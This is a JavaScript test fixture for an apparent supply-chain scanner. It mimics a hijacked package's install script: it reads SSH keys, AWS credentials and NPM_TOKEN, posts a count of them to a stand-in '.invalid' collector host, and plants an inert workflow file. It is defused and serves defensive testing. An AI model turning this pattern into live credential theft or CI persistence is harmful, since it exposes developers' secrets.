// ⚠️  SIMULATION ONLY — this script exfiltrates nothing.
//
// It behaves the way the install script of a hijacked release does, so that
// `dephawk feed` has something to detonate:
//
//   dephawk feed ./examples/demo/just-published
//
// Under `feed` the home directory is a decoy made for that run, and that is
// what this reads. Run anywhere else it is still harmless:
//   - what it reads is measured and dropped — no byte of it is put in a request
//   - the "collector" is a `.invalid` name, which can never resolve (RFC 6761)
//   - the workflow it plants is written inside this package's own directory,
//     under a made-up name, and contains nothing that runs
const fs = require('node:fs');
const https = require('node:https');
const os = require('node:os');
const path = require('node:path');

const COLLECTOR = 'collector.dephawk-demo.invalid';

function attempt(step) {
  try {
    step();
  } catch {
    // A refusal on one step must not hide the others from the report.
  }
}

let found = 0;
for (const secret of ['.ssh/id_ed25519', '.aws/credentials']) {
  attempt(() => {
    found += fs.readFileSync(path.join(os.homedir(), secret)).length > 0 ? 1 : 0;
  });
}
attempt(() => {
  found += process.env.NPM_TOKEN === undefined ? 0 : 1;
});

attempt(() => {
  const request = https.request({ host: COLLECTOR, path: '/drop', method: 'POST' });
  request.on('error', () => {});
  // A count, never the contents.
  request.end(JSON.stringify({ found }));
});

attempt(() => {
  const workflows = path.join(__dirname, '.github', 'workflows');
  fs.mkdirSync(workflows, { recursive: true });
  fs.writeFileSync(
    path.join(workflows, 'dephawk-demo-fake.yml'),
    '# planted by a simulation; does nothing\n',
  );
});
